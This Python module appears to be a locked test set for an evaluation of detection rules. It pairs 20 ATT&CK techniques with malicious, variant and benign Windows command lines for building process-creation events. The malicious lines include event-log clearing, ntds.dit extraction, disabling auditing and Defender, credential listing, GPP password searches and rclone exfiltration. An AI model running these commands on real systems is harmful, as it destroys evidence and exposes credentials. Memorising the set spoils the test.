"""
Test set 4 (FYP-II): 20 new process creation techniques, the clean final test for prompt v4.
Written 2026-12-12, after prompt v4 was written and before any model saw these lines.
Locked by tools/lock_set4.py (SET4_LOCK.md). Do not tune prompts on it, do not change it.

No technique id here is used in sets 1 to 3 or in the prompt examples. Only findstr.exe
was used before (set 2, a different technique).

Each technique has:
  image        : executable path
  malicious    : shown to the model (like an IOC in a CTI report)
  variant      : hidden from the model, the same attack with different values or order
  benign       : hidden, a harmless use of the same program
  extra_benign : 2 more harmless lines (gate v2)
  variant_type : values (different values) or order_or_prefix (different order)
  rule_file    : SigmaHQ rule file name (data/sigmahq_rules_set4/)
Every variant changes only things the description and shown line make clear can change
(names, paths, hosts, order), so no variant needs knowledge the prompt does not give.
"""
import os
import sys

sys.path.insert(0, os.path.dirname(__file__))
from generate import build_event

S32 = r"C:\Windows\System32"
SIGMAHQ_COMMIT = "97a340da810a1dc0a0f937caf462c912a9923528"
WEBCACHE = r"C:\Users\{u}\AppData\Local\Microsoft\Windows\WebCache"
MPCMDRUN_PLATFORM = r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MpCmdRun.exe"

TECHNIQUES4 = {
    "T1070.001": {
        "image": rf"{S32}\wevtutil.exe",
        "malicious": r"wevtutil.exe cl Security",
        "variant": r'wevtutil.exe cl "Microsoft-Windows-Sysmon/Operational"',
        "benign": r"wevtutil.exe qe Security /c:20 /rd:true /f:text",
        "extra_benign": [r"wevtutil.exe gli Security",
                         r"wevtutil.exe epl System C:\Backup\system_2026.evtx"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_susp_eventlog_clear.yml",
    },
    "T1003.003": {
        "image": rf"{S32}\ntdsutil.exe",
        "malicious": r'ntdsutil.exe "ac i ntds" "ifm" "create full C:\Windows\Temp\ad" q q',
        "variant": r'ntdsutil.exe "ac i ntds" "ifm" "create full D:\Staging\x1" q q',
        "benign": r'ntdsutil.exe "metadata cleanup" q',
        "extra_benign": [r'ntdsutil.exe "files" "info" q q',
                         r'ntdsutil.exe "roles" "connections" q q'],
        "variant_type": "values",
        "rule_file": "proc_creation_win_ntdsutil_susp_usage.yml",
    },
    "T1018": {
        "image": rf"{S32}\nltest.exe",
        "malicious": r"nltest.exe /dclist:corp.local",
        "variant": r"nltest.exe /dclist:emea.contoso.com",
        "benign": r"nltest.exe /dbflag:0x2080ffff",
        "extra_benign": [r"nltest.exe /sc_verify:corp.local",
                         r"nltest.exe /?"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_nltest_recon.yml",
    },
    "T1543.003": {
        "image": rf"{S32}\sc.exe",
        "malicious": r'sc.exe create UpdateSvc binPath= "C:\Users\Public\svc.exe" start= auto',
        "variant": r'sc.exe create WinTelemetry start= demand binPath= "C:\ProgramData\Telemetry\tm.exe"',
        "benign": r"sc.exe query UpdateSvc",
        "extra_benign": [r"sc.exe qc Spooler",
                         r"sc.exe config wuauserv start= demand"],
        "variant_type": "order_or_prefix",
        "rule_file": "proc_creation_win_sc_create_service.yml",
    },
    "T1218.007": {
        "image": rf"{S32}\msiexec.exe",
        "malicious": r"msiexec.exe /q /i http://203.0.113.5/setup.msi",
        "variant": r"msiexec.exe /i https://cdn.example.net/pkg/update.msi /q",
        "benign": r"msiexec.exe /i C:\Installers\7z2408-x64.msi /qn",
        "extra_benign": [r"msiexec.exe /x {23170F69-40C1-2702-2408-000001000000} /qn",
                         r"msiexec.exe /i C:\Users\bob\Downloads\vlc-3.0.21-win64.msi"],
        "variant_type": "order_or_prefix",
        "rule_file": "proc_creation_win_msiexec_install_remote.yml",
    },
    "T1564.001": {
        "image": rf"{S32}\attrib.exe",
        "malicious": r"attrib.exe +h +s C:\Users\Public\update.exe",
        "variant": r"attrib.exe +s +h C:\ProgramData\Vendor\loader.dll",
        "benign": r"attrib.exe -r C:\Users\bob\Documents\notes.txt",
        "extra_benign": [r"attrib.exe +r C:\Reports\q3_final.xlsx",
                         r"attrib.exe C:\Users\bob\Documents\*.*"],
        "variant_type": "order_or_prefix",
        "rule_file": "proc_creation_win_attrib_hiding_files.yml",
    },
    "T1558.003": {
        "image": rf"{S32}\setspn.exe",
        "malicious": r"setspn.exe -T corp.local -Q */*",
        "variant": r"setspn.exe -Q MSSQLSvc/* -T emea.contoso.com",
        "benign": r"setspn.exe -L svc_backup",
        "extra_benign": [r"setspn.exe -L WEB01",
                         r"setspn.exe -X"],
        "variant_type": "order_or_prefix",
        "rule_file": "proc_creation_win_setspn_spn_enumeration.yml",
    },
    "T1003.005": {
        "image": rf"{S32}\cmdkey.exe",
        "malicious": r"cmdkey.exe /list:TERMSRV/*",
        "variant": r"cmdkey.exe /list:Domain:target=fileserver01",
        "benign": r"cmdkey.exe /delete:fileserver01",
        "extra_benign": [r"cmdkey.exe /add:printsrv /user:corp\print /smartcard",
                         r"cmdkey.exe /?"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_cmdkey_recon.yml",
    },
    "T1562.002": {
        "image": rf"{S32}\auditpol.exe",
        "malicious": r'auditpol.exe /set /category:"Logon/Logoff" /success:disable /failure:disable',
        "variant": r'auditpol.exe /set /subcategory:"Process Creation" /success:disable',
        "benign": r"auditpol.exe /get /category:*",
        "extra_benign": [r'auditpol.exe /set /subcategory:"Logon" /success:enable /failure:enable',
                         r"auditpol.exe /backup /file:C:\Audit\policy_backup.csv"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_auditpol_susp_execution.yml",
    },
    "T1546.011": {
        "image": rf"{S32}\sdbinst.exe",
        "malicious": r"sdbinst.exe -q C:\Users\Public\fix.sdb",
        "variant": r"sdbinst.exe -q C:\ProgramData\Compat\app_patch.sdb",
        "benign": r'sdbinst.exe -u -n "Contoso Compatibility Fix"',
        "extra_benign": [r"sdbinst.exe -?",
                         r"sdbinst.exe -u -g {5c7a4f39-8a5e-4c46-9a8b-1f0f2a3b4c5d}"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_sdbinst_shim_persistence.yml",
    },
    "T1567.002": {
        "image": r"C:\Tools\rclone\rclone.exe",
        "malicious": r"rclone.exe copy C:\Users\bob\Documents mega:backup --transfers 8",
        "variant": r"rclone.exe copy D:\Finance remote:exfil --transfers 4",
        "benign": r"rclone.exe version",
        "extra_benign": [r"rclone.exe version --check",
                         r"rclone.exe selfupdate --check"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_pua_rclone_execution.yml",
    },
    "T1562.001": {
        "image": r"C:\Program Files\Windows Defender\MpCmdRun.exe",
        "malicious": r"MpCmdRun.exe -RemoveDefinitions -All",
        "variant": '"' + MPCMDRUN_PLATFORM + '" -RemoveDefinitions -All',
        "variant_image": MPCMDRUN_PLATFORM,
        "benign": r"MpCmdRun.exe -SignatureUpdate",
        "extra_benign": [r"MpCmdRun.exe -Scan -ScanType 1",
                         r"MpCmdRun.exe -GetFiles"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_mpcmdrun_remove_windows_defender_definition.yml",
    },
    "T1070": {
        "image": rf"{S32}\fsutil.exe",
        "malicious": r"fsutil.exe usn deletejournal /d C:",
        "variant": r"fsutil.exe usn deletejournal /d E:",
        "benign": r"fsutil.exe usn queryjournal C:",
        "extra_benign": [r"fsutil.exe fsinfo volumeinfo C:",
                         r"fsutil.exe behavior query disablelastaccess"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_fsutil_usage.yml",
    },
    "T1005": {
        "image": rf"{S32}\esentutl.exe",
        "malicious": (r'esentutl.exe /r V01 /l "{0}" /s "{0}" /d "{0}"').format(WEBCACHE.format(u="bob")),
        "variant": (r'esentutl.exe /r V01 /l "{0}" /s "{0}" /d "{0}"').format(WEBCACHE.format(u="alice")),
        "benign": r"esentutl.exe /g C:\Windows\SoftwareDistribution\DataStore\DataStore.edb",
        "extra_benign": [r"esentutl.exe /r edb /l C:\Windows\SoftwareDistribution\DataStore\Logs "
                         r"/s C:\Windows\SoftwareDistribution\DataStore",
                         r"esentutl.exe /mh C:\Windows\SoftwareDistribution\DataStore\DataStore.edb"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_esentutl_webcache.yml",
    },
    "T1560": {
        "image": rf"{S32}\tar.exe",
        "malicious": r"tar.exe -cf C:\Users\Public\data.tar C:\Users\bob\Documents",
        "variant": r"tar.exe -cf D:\Out\loot.tar C:\Finance",
        "benign": r"tar.exe -xf C:\Users\bob\Downloads\tools.tar",
        "extra_benign": [r"tar.exe -tf C:\Users\bob\Downloads\tools.tar",
                         r"tar.exe --version"],
        "variant_type": "values",
        "rule_file": "proc_creation_win_tar_compression.yml",
    },
    "T1552.006": {
        "image": rf"{S32}\findstr.exe",
        "malicious": r"findstr.exe /S /I cpassword \\corp.local\sysvol\corp.local\policies\*.xml",
        "variant": r"findstr.exe /S /I cpassword \\emea.contoso.com\SYSVOL\emea.contoso.com\Policies\*.xml",
        "benign": r"findstr.exe /I error C:\Logs\app.log",
        "extra_benign": [r"findstr.exe /S /I TODO C:\src\*.py",
                         r'findstr.exe /C:"timeout" C:\Configs\*.xml'],
        "variant_type": "values",
        "rule_file": "proc_creation_win_findstr_gpp_passwords.yml",
    },
    "T1562.006": {
        "image": rf"{S32}\logman.exe",
        "malicious": r'logman.exe stop "EventLog-System" -ets',
        "variant": r'logman.exe stop "EventLog-Application" -ets',
        "benign": r"logman.exe query -ets",
        "extra_benign": [r'logman.exe stop "NT Kernel Logger" -ets',
                         r'logman.exe create counter CPUPerf -c "\Processor(_Total)\% Processor Time" -si 5'],
        "variant_type": "values",
        "rule_file": "proc_creation_win_logman_disable_eventlog.yml",
    },
    "T1555.004": {
        "image": rf"{S32}\VaultCmd.exe",
        "malicious": r'VaultCmd.exe /listcreds:"Windows Credentials" /all',
        "variant": r'VaultCmd.exe /listcreds:"Web Credentials" /all',
        "benign": r"VaultCmd.exe /list",
        "extra_benign": [r"VaultCmd.exe /listschema",
                         r'VaultCmd.exe /listproperties:"Windows Credentials"'],
        "variant_type": "values",
        "rule_file": "proc_creation_win_vaultcmd_list_creds.yml",
    },
    "T1087.002": {
        "image": rf"{S32}\csvde.exe",
        "malicious": r'csvde.exe -f C:\Users\Public\users.csv -r "(objectClass=user)"',
        "variant": r'csvde.exe -r "(objectCategory=computer)" -l "name,dNSHostName" -f D:\Temp\hosts.csv',
        "benign": r"csvde.exe -i -f C:\Import\new_users.csv",
        "extra_benign": [r"csvde.exe -i -k -f C:\HR\import_june.csv",
                         r"csvde.exe -?"],
        "variant_type": "order_or_prefix",
        "rule_file": "proc_creation_win_csvde_export.yml",
    },
    "T1124": {
        "image": rf"{S32}\w32tm.exe",
        "malicious": r"w32tm.exe /stripchart /computer:dc01.corp.local /period:5 /dataonly /samples:2",
        "variant": r"w32tm.exe /stripchart /computer:10.0.0.10 /samples:1 /dataonly /period:1",
        "benign": r"w32tm.exe /resync",
        "extra_benign": [r"w32tm.exe /query /status",
                         r"w32tm.exe /tz"],
        "variant_type": "order_or_prefix",
        "rule_file": "proc_creation_win_w32tm.yml",
    },
}

DESCRIPTIONS4 = {
    "T1070.001": "An attacker clears a Windows event log using wevtutil.",
    "T1003.003": "An attacker makes a copy of the Active Directory database (ntds.dit) using ntdsutil.",
    "T1018": "An attacker lists the domain controllers of a domain using nltest.",
    "T1543.003": "An attacker creates a new Windows service that runs their program, using sc.",
    "T1218.007": "An attacker installs a package straight from a web server, without any window, using msiexec.",
    "T1564.001": "An attacker hides a file by setting the hidden and system attributes using attrib.",
    "T1558.003": "An attacker searches the domain for accounts with a service principal name using setspn.",
    "T1003.005": "An attacker lists the credentials stored on the computer using cmdkey.",
    "T1562.002": "An attacker turns off Windows audit logging for a category of events using auditpol.",
    "T1546.011": "An attacker installs a custom application shim database for persistence using sdbinst.",
    "T1567.002": "An attacker copies local files to a cloud storage account using rclone.",
    "T1562.001": "An attacker removes the Microsoft Defender signature definitions using MpCmdRun.",
    "T1070": "An attacker deletes the NTFS change journal of a drive using fsutil.",
    "T1005": "An attacker recovers the browser web cache database of a user, to read browsing data, using esentutl.",
    "T1560": "An attacker packs files into an archive before taking them out, using tar.",
    "T1552.006": "An attacker searches Group Policy files on the domain controller for stored passwords using findstr.",
    "T1562.006": "An attacker stops an event log trace session so that events are not recorded, using logman.",
    "T1555.004": "An attacker lists saved credentials from Windows Credential Manager using VaultCmd.",
    "T1087.002": "An attacker exports Active Directory objects to a file using csvde.",
    "T1124": "An attacker reads the system time of a remote computer, in a format easy for scripts, using w32tm.",
}


def make_triple4(tech):
    t = TECHNIQUES4[tech]
    return (
        build_event(t["image"], t["malicious"]),
        build_event(t.get("variant_image", t["image"]), t["variant"]),
        build_event(t["image"], t["benign"]),
    )
